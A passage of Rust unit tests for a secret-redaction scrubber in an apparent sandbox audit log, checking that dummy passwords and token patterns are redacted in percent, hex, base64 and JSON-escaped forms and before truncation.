    assert_eq!(
        a(&["tool", "--token"]),
        ["tool", "--token"],
        "trailing flag without value"
    );
    let out = a(&["--TOKEN=Abcdef123"]);
    assert!(!out[0].contains("Abcdef123"), "{out:?}");
    assert!(out[0].starts_with("--TOKEN="), "flag name kept: {out:?}");
    let out = a(&["--author=bob"]);
    assert!(!out[0].contains("bob"), "'auth' substring matches: {out:?}");
    let out = a(&["api_key=v1", "Foo=bar"]);
    assert!(!out[0].contains("v1"));
    assert_eq!(out[1], "Foo=bar");
    let out = a(&["-t", "visible", "--count", "3"]);
    assert_eq!(
        out,
        ["-t", "visible", "--count", "3"],
        "unrelated flags untouched"
    );
    let out = a(&["echo", &format!("ghp_{}", "Z".repeat(36))]);
    assert!(
        !out[1].contains("ZZZZ"),
        "pattern detectors also apply to argv"
    );
}

// ================================================================== review round 2

/// Every character of `s` written as `\uXXXX` (surrogate pairs outside the BMP).
fn json_all_u(s: &str, upper: bool) -> String {
    let mut out = String::new();
    for u in s.encode_utf16() {
        if upper {
            out.push_str(&format!("\\u{u:04X}"));
        } else {
            out.push_str(&format!("\\u{u:04x}"));
        }
    }
    out
}

/// JSON-escape like Python's `json.dumps(ensure_ascii=True)`: short escapes, `\uXXXX` for non-ASCII.
fn json_ascii(s: &str) -> String {
    let mut out = String::new();
    for c in s.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            c if c.is_ascii() && !c.is_ascii_control() => out.push(c),
            c => {
                let mut buf = [0u16; 2];
                for u in c.encode_utf16(&mut buf) {
                    out.push_str(&format!("\\u{u:04x}"));
                }
            }
        }
    }
    out
}

#[track_caller]
fn exact(s: &Scrubber, form: &str, name: &str) {
    let out = s.scrub_str(&format!("<<{form}>>"));
    assert_eq!(out, format!("<<[REDACTED:{name}]>>"), "form {form:?}");
}

// @spec AUD-SCRUB-002
#[test]
fn multibyte_utf8_secret_in_every_form() {
    let pw = "pässwörd_1234";
    let mut s = Scrubber::new();
    s.add_secret("db", pw.as_bytes());
    let all_pct = |upper: bool| -> String {
        pw.bytes()
            .map(|b| {
                if upper {
                    format!("%{b:02X}")
                } else {
                    format!("%{b:02x}")
                }
            })
            .collect()
    };
    for form in [
        pw.to_string(),
        all_pct(true),
        all_pct(false),
        "p%C3%A4ssw%C3%B6rd_1234".into(),
        "p%c3%a4ssw%c3%b6rd_1234".into(),
        "p%C3%a4ssw%c3%B6rd%5F1234".into(),
        hex::encode(pw),
        hex::encode(pw).to_uppercase(),
        json_ascii(pw),
        json_ascii(pw)
            .replace("\\u00e4", "\\u00E4")
            .replace("\\u00f6", "\\u00F6"),
        json_all_u(pw, false),
        json_all_u(pw, true),
    ] {
        exact(&s, &form, "db");
    }
    // Base64 at every alignment, both alphabets: the bytes determined only by the secret are gone.
    for p in 0..3usize {
        for engine in [&STANDARD, &URL_SAFE] {
            let mut plain = vec![b'Q'; p];
            plain.extend_from_slice(pw.as_bytes());
            plain.extend_from_slice(b"QQQ");
            let enc = engine.encode(&plain);
            let core = &enc[(8 * p).div_ceil(6)..(8 * (p + pw.len())) / 6];
            let out = s.scrub_str(&enc);
            assert!(
                !out.contains(core) && out.contains("[REDACTED:db]"),
                "alignment {p}: {out}"
            );
        }
    }
    // Near misses survive untouched.
    for near in [
        "pässwörd_1235",
        "passwörd_1234",
        "p%C3%A4ssw%C3%B6rd_123",
        "p\\u00e4ssw\\u00f6rd_1235",
    ] {
        assert_eq!(s.scrub_str(near), near, "false positive on {near}");
    }
}

// @spec AUD-SCRUB-002
#[test]
fn json_escape_variants_of_special_characters() {
    let j = "a\"b\\c/d=e&f<g>h'i😀j";
    let mut s = Scrubber::new();
    s.add_secret("j", j.as_bytes());
    let serde_form = serde_json::to_string(j).unwrap();
    let serde_form = serde_form[1..serde_form.len() - 1].to_string();
    let go_form = serde_form
        .replace('<', "\\u003c")
        .replace('>', "\\u003e")
        .replace('&', "\\u0026");
    let forms = [
        serde_form.clone(),
        serde_form.replace('/', "\\/"),
        go_form.clone(),
        go_form
            .replace("\\u003c", "\\u003C")
            .replace("\\u003e", "\\u003E"),
        serde_form
            .replace("\\\"", "\\u0022")
            .replace("\\\\", "\\u005c")
            .replace('=', "\\u003d")
            .replace('\'', "\\u0027"),
        json_ascii(j),
        json_all_u(j, false),
        json_all_u(j, true),
    ];
    for f in &forms {
        assert_ne!(f, j, "variant must differ from the raw value");
        exact(&s, f, "j");
    }
    exact(&s, j, "j");
    // A lone backslash before an ordinary character is not an escape of the secret.
    let not_it = "a\"b\\c/d=e&f<g>h'i😀k";
    assert_eq!(s.scrub_str(not_it), not_it);
}

// @spec AUD-SCRUB-002
#[test]
fn non_ascii_json_whitespace_escapes_in_secret() {
    let v = "line1\nline2\ttab\r";
    let mut s = Scrubber::new();
    s.add_secret("ml", v.as_bytes());
    exact(&s, "line1\\nline2\\ttab\\r", "ml");
    exact(&s, "line1\\u000aline2\\u0009tab\\u000D", "ml");
    exact(&s, v, "ml");
}

// @spec AUD-REC-008, AUD-SCRUB-001
#[test]
fn scrubbing_happens_before_truncation_so_a_straddling_secret_cannot_leak() {
    let straddle = format!("{}{SECRET}", "a".repeat(4090));
    let pattern = format!("{}ghp_{}", "b".repeat(4080), "Z".repeat(36));
    let v = parsed(&write_session(
        vec![event(
            1,
            EventType::NetRequest,
            json!({"s": straddle, "p": pattern}),
        )],
        Some(("github", SECRET.as_bytes())),
    ));
    let d = &v.iter().find(|r| r["type"] == "net.request").unwrap()["data"];
    // 4090 + len("[REDACTED:github]") = 4107 bytes → cut to 4096, 11 removed.
    assert_eq!(d["s"], format!("{}[REDAC…[+11 bytes]", "a".repeat(4090)));
    let p = d["p"].as_str().unwrap();
    assert!(!p.contains("ghp_") && !p.contains("ZZZZ"), "{}", &p[4070..]);
    assert!(
        p.starts_with(&"b".repeat(4080)) && p.contains("…[+"),
        "{}",
        &p[4070..]
    );
    assert!(
        !v.iter().any(|r| r.to_string().contains("s3cr3t")),
        "secret prefix leaked"
    );
}

/// The kernel clock that keeps counting while the machine sleeps.
fn sleep_counting_ns() -> u64 {
    #[cfg(target_os = "macos")]
    let id = libc::CLOCK_MONOTONIC;
    #[cfg(target_os = "linux")]
    let id = libc::CLOCK_BOOTTIME;
    let mut t = libc::timespec {
        tv_sec: 0,
        tv_nsec: 0,
    };
    // SAFETY: t is a valid timespec.
    assert_eq!(unsafe { libc::clock_gettime(id, &mut t) }, 0);
    t.tv_sec as u64 * 1_000_000_000 + t.tv_nsec as u64
}

// @spec AUD-REC-004
#[test]
fn ev_ns_clock_counts_time_asleep() {
    use sandbox_core::audit::time::{clock_ns, now_ns};
    // clock_ns reads the sleep-counting clock (Rust's Instant doesn't count sleep).
    let a = sleep_counting_ns();
    let c = clock_ns();
    let b = sleep_counting_ns();
    assert!(a <= c && c <= b, "{a} <= {c} <= {b}");
    // now_ns is that clock minus a fixed start.
    let off1 = clock_ns() as i128 - now_ns() as i128;
    std::thread::sleep(std::time::Duration::from_millis(30));
    let off2 = clock_ns() as i128 - now_ns() as i128;
    assert!((off1 - off2).abs() < 1_000_000, "{off1} vs {off2}");
    assert!(now_ns() < clock_ns());
}
